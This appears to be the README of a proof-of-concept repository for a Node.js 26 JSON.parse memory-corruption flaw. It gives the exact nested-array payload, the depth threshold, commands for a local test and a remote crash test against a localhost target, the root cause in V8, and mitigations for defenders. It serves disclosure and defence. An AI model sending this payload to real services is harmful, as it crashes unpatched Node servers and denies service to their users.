# CVE-2026-143945 — Node.js `JSON.parse()` memory corruption

Reproduction and analysis of a memory-corruption vulnerability in the V8 JSON
parser shipped with **Node.js 26.0.0 – 26.15.0** (V8 14.6.202.34-node.58/59).

A malformed, deeply-nested JSON document makes `JSON.parse()` corrupt process
memory **even though it throws `SyntaxError` and the caller catches it**. Any
later operation that reuses that data (or the heap) can misbehave and crash the
process. Reachable remotely and unauthenticated by anything that parses a
request body with `JSON.parse()` — including framework JSON body parsers.

| | |
|---|---|
| **CVE** | CVE-2026-143945 |
| **Type** | Use-after-free (CWE-416) → type confusion → DoS |
| **Affected** | Node.js 26.0.0 – 26.15.0 |
| **Not affected** | Node.js 22.x, 24.x (older V8); Node.js 26.15.1+ |
| **Fixed in** | Node.js 26.15.1 (backport of upstream V8 `c00d450dc6098c50b94569ec8ae8a5c0ca77cb7f`) |
| **Vendor advisory** | <https://nodejs.org/en/blog/vulnerability/december-2026-json-parse-vulnerability> |
| **Reporter** | Tyler Nighswander, with Claude and Anthropic Research |

## What this repository demonstrates (and what it does not)

**Demonstrates** — verified on Node 26.15.0 and clean on 26.15.1 / 22.18.0:

- A *caught* `SyntaxError` from `JSON.parse()` leaves the same string / the heap
  corrupted.
- The corruption produces a **type confusion**: reusing the string makes
  `String.prototype.split()` return a `String` (`"\x00\x00\x00"`) where an
  `Array` is required.
- A **remote, unauthenticated denial of service**: one HTTP request crashes a
  minimal JSON service.

**Does not demonstrate** — and this project makes no attempt at:

- Remote code execution. A working RCE against a stock Node 26.15.0 binary was
  reported to and reproduced by the Node.js security team, but it is
  **binary-specific and not public**. The public impact of this PoC is memory
  corruption and denial of service. Do not describe it as an "RCE PoC".

## Files

| File | Purpose |
|---|---|
| `poc/local_poc.js` | Local demonstration of the corruption / type confusion. |
| `poc/remote_poc.py` | Single-request remote trigger (DoS) with `--dry-run`. |
| `poc/http-target.js` | Minimal intentionally-vulnerable JSON service to test against. |

## Requirements

- Two Node.js builds to compare: a **vulnerable** one (26.0.0 – 26.15.0) and a
  **fixed** one (26.15.1+). Download the official tarballs:
  ```bash
  curl -O https://nodejs.org/dist/v26.15.0/node-v26.15.0-linux-x64.tar.xz
  tar xf node-v26.15.0-linux-x64.tar.xz
  ```
- Python 3 (stdlib only) for the remote trigger.

## Quick start

### 1. Local demonstration

```bash
./node-v26.15.0-linux-x64/bin/node poc/local_poc.js
```

Vulnerable build:

```
node v26.15.0   v8 14.6.202.34-node.58   depth=10000

[1] JSON.parse(malformed)    threw: SyntaxError   <- caught; the error is not the bug
[2] split('\n') on reuse   typeof=string  isArray=false  length=3 (expected: object / true / 10001)
    ==> VULNERABLE: String.prototype.split() returned string, not an Array  [type confusion]
    confused value: 3 char(s), charCodes [0, 0, 0]
[3] control (no JSON.parse) isArray=true length=10001 (expected true/10001)  OK
[4] churning heap (a vulnerable process may die here) ...
    allocated 2000 arrays; survived

result: VULNERABLE
```

Fixed build (26.15.1) prints `isArray=true length=10001` and `result: clean`.
Step `[3]` is a control: the same string work **without** the failing parse is
always correct, proving the parse is what corrupts state.

### 2. Remote trigger (DoS)

Terminal A — start the vulnerable target:

```bash
./node-v26.15.0-linux-x64/bin/node poc/http-target.js
# [target] listening on 127.0.0.1:18080 — node v26.15.0
```

Terminal B — send one request:

```bash
python3 poc/remote_poc.py 127.0.0.1 18080
```

```
[*] target  http://127.0.0.1:18080/
[*] payload 40002 bytes, depth 10000 (shape: '[1,\n' x 10000 + '1]')
[!] target connection FAILED: connection closed with no response
    -> consistent with a crash (DoS). Verify the process is gone / restarts.
```

The target segfaults (exit 139). Against the fixed 26.15.1 build the same
request returns `HTTP/1.1 200 OK` and the process survives.

Show the payload without sending it (safe target prep / documentation):

```bash
python3 poc/remote_poc.py 127.0.0.1 18080 --dry-run
```

## The payload

```
'[1,\n' × 10000  +  '1]'
```

- **Shape matters.** Only this `'[1,'` + newline pattern triggers the bug. I
  tested `'[' × N`, `'[{' × N`, and `'[1,' × N` (no newline): none produce the
  confusion.
- **Depth must be ≳ 7200.** Bisected: clean at 7000, corrupt at 7200. 10000 is a
  safe default (`--depth` / `argv[2]`).
- The trailing `1]` does **not** close the 10000 open brackets, so `JSON.parse()`
  throws `SyntaxError` — that throw is the vulnerable code path.
- ≈ 40 KB total, inside default body limits (Express 100 KB, Fastify 1 MB).

## Real-world reachability

The crash reliably needs the application to **reuse the parsed body** after the
failed parse — an endpoint that echoes the data back or does string work on it.
This repo's `http-target.js` does exactly that (`body.split('\n')`).

A handler that parses the body, catches the error, and replies with a constant
**may not crash** — I tested this: a minimal non-echo API survived 25 repeat
sends of the payload. So the accurate statement is *"any endpoint that parses
the body and reuses it"*, not *"any endpoint"*. It also matches the vendor's
note that the RCE precondition included an endpoint that returns the parsed
data back to the attacker.

Other notes:

- A reverse proxy (nginx) in front stops the known RCE but **not** the crash —
  the DoS still lands.
- Version/build details (stack size, heap state) change *where* it faults, not
  *whether*.

## Root cause (short version)

In `deps/v8/src/json/json-parser.cc`, `ParseJsonValue()` pushes a
`JsonContinuation` — which owns a `HandleScope` — onto a
`std::vector<JsonContinuation> cont_stack` for every opened `[` / `{`. Several
error paths return early via the `EXPECT_RETURN_ON_ERROR` /
`EXPECT_NEXT_RETURN_ON_ERROR` macros, which are bare `return ret;` and therefore
**skip the LIFO teardown loop** that closes those handle scopes:

```cpp
#define EXPECT_RETURN_ON_ERROR(token, msg, ret) \
  if (V8_UNLIKELY(!Expect<token>(msg))) {       \
    return ret;                                 \
  }                                             \
// returns without unwinding cont_stack
```

The abandoned continuation stack means per-level `HandleScope` destructors run
out of LIFO order and free a handle block still in use — a use-after-free that
later heap activity turns into a type confusion. The fix ("Encapsulate
continuation stack in `JsonContinuations`") makes teardown RAII/LIFO.

See [`docs/technical-analysis.md`](docs/technical-analysis.md) for the detailed
walk-through, the crash backtrace, and observations from heap-grooming
experiments.

## Mitigation (defenders)

- **Patch.** Upgrade to Node.js **26.15.1 or later** and restart every Node 26
  process, including containers built from older base images.
- **Nesting-depth limit.** Reject or truncate request bodies nested more than a
  few hundred levels deep — a JSON depth limit is a hard stop (the bug needs
  ≳ 7000).
- **Body-size limit** below ~20 KB also blocks this specific 40 KB payload.
- **Detection.** Watch for a single POST carrying tens of thousands of `[`/`{`
  bytes followed by `SyntaxError` and a connection reset; and for Node 26.x
  services dying with `SIGSEGV` / exit 139.

## Legal / ethics

For authorised testing and research only. Use against systems you own or have
explicit written permission to test. Provided as-is, with no warranty. See
[`LICENSE`](LICENSE).

## References

- Node.js security advisory: <https://nodejs.org/en/blog/vulnerability/december-2026-json-parse-vulnerability>
- Upstream V8 fix: `c00d450dc6098c50b94569ec8ae8a5c0ca77cb7f`
